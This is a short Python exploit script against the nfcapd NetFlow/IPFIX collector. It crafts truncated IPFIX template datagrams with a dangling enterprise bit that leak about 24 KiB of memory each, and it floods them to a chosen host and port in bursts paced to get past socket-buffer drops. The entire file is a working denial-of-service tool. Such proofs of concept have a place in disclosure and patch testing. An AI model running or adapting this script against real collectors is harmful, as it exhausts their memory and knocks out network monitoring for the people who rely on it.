#!/usr/bin/env python3
"""nfcapd IPFIX template parser memory leak (CWE-401).

The IPFIX template parser allocates a sequence table for every template record.
When the last field descriptor carries the enterprise bit and the template set
ends before the enterprise number, the parser returns without releasing the
table.  Every datagram leaks (field count + 4) * sizeof(sequence_t) bytes,
24 KiB with the maximum field count of 1024.

The datagrams are sent in small bursts: a burst larger than the receive socket
buffer is dropped by the kernel and would not reach the collector.

Usage: exp.py <host> <port> [count]
"""
import socket
import struct
import sys
import time

MAX_TEMPLATE_FIELDS = 1024
TEMPLATE_SET_ID = 2
TEMPLATE_ID = 300
ELEMENT_SOURCE_IPV4 = 8


def packet(fields=MAX_TEMPLATE_FIELDS):
    template = struct.pack("!HH", TEMPLATE_ID, fields)
    for i in range(fields):
        element_type = ELEMENT_SOURCE_IPV4
        if i == fields - 1:
            # enterprise bit set: the collector now expects 4 more bytes
            # (the enterprise number) which the truncated set does not contain
            element_type |= 0x8000
        template += struct.pack("!HH", element_type, 4)
    body = struct.pack("!HH", TEMPLATE_SET_ID, len(template) + 4) + template
    header = struct.pack("!HHIII", 10, len(body) + 16, 0, 1, 1)
    return header + body


host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 9995
count = int(sys.argv[3]) if len(sys.argv) > 3 else 1
data = packet()
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
for i in range(count):
    sock.sendto(data, (host, port))
    if i % 100 == 99:
        time.sleep(0.002)
print("sent %d datagram(s) of %d bytes to %s:%d" % (count, len(data), host, port))
